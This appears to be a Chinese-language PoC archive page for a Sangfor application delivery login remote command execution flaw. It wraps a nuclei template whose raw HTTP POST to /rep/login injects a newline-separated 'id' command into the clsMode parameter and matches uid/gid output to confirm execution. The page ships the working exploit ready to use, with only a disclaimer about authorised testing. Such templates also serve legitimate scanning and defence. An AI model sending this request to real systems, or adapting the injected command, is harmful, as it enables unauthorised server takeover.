---
title: 'sangfor-login-rce: Sangfor Application Login - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: 深信服
product: Sangfor Application Login
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sangfor/sangfor-login-rce.yaml
biupoc_url: https://poc.biu.life/ti/FA8hFcXZlLULKLzHEC3xnk-YquYVJmLPbpGLO4KT2kKC_XrJ5IDCp0Oq1mQiPrulnTgX-iFJUKVLMg_IscmJ74lQ2Ot_FhDAGCRX4JTDfxcV7AVQhNA
references:
- https://github.com/master-abc/cve/issues/14
- https://github.com/master-abc/cve/issues/12
- https://www.sentinelone.com/vulnerability-database/cve-2025-12916/
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://vulncheck.com/advisories/sangfor-ngaf-username-rce
- https://nvd.nist.gov/vuln/detail/CVE-2023-30805
- https://www.sentinelone.com/vulnerability-database/cve-2023-30806/
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
---

# sangfor-login-rce: Sangfor Application Login - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FA8hFcXZlLULKLzHEC3xnk-YquYVJmLPbpGLO4KT2kKC_XrJ5IDCp0Oq1mQiPrulnTgX-iFJUKVLMg_IscmJ74lQ2Ot_FhDAGCRX4JTDfxcV7AVQhNA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Sangfor Application Login
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sangfor application delivery management system login has a remote command execution vulnerability, through which an attacker can obtain server privileges and execute arbitrary commands

## PoC

```yaml
id: sangfor-login-rce

info:
  name: Sangfor Application Login - Remote Command Execution
  author: SleepingBag945
  severity: critical
  description: |
    Sangfor application delivery management system login has a remote command execution vulnerability, through which an attacker can obtain server privileges and execute arbitrary commands
  reference:
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/sangfor-login-rce.yaml
  classification:
    cwe-id: CWE-78
  metadata:
    verified: true
    max-request: 1
    fofa-query: fid="iaytNA57019/kADk8Nev7g=="
  tags: sangfor,rce,vuln

http:
  - raw:
      - |
        POST /rep/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        clsMode=cls_mode_login%0Aid%0A&index=index&log_type=report&loginType=account&page=login&rnd=0&userID=admin&userPsw=123

    matchers:
      - type: dsl
        dsl:
          - status_code == 200
          - regex("uid=([0-9(a-z)]+) gid=([0-9(a-z)]+) groups=([0-9(a-z)]+)", body)
          - contains(body, "cluster_mode_others")
        condition: and
# digest: 4a0a0047304502203bec25f4a3e6890f9f2ef16da58793624aab9890733db7fde42d38cb7455abeb0221009faf228c949e51c31a5f02c9bb367fe4b33557199af3bccfbe00efa5ba7ce6c2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_sangfor-login-rce-sangfor-application-login-remote-command-execution.yaml`](../../pocs/2025/2025_sangfor-login-rce-sangfor-application-login-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/sangfor/sangfor-login-rce.yaml
- https://github.com/master-abc/cve/issues/14
- https://github.com/master-abc/cve/issues/12
- https://www.sentinelone.com/vulnerability-database/cve-2025-12916/
- https://labs.watchtowr.com/yet-more-unauth-remote-command-execution-vulns-in-firewalls-sangfor-edition/
- https://vulncheck.com/advisories/sangfor-ngaf-username-rce
- https://nvd.nist.gov/vuln/detail/CVE-2023-30805
- https://www.sentinelone.com/vulnerability-database/cve-2023-30806/
- https://www.sangfor.com/blog/cybersecurity/sangfor-endpoint-secure-remote-command-execution-vulnerability
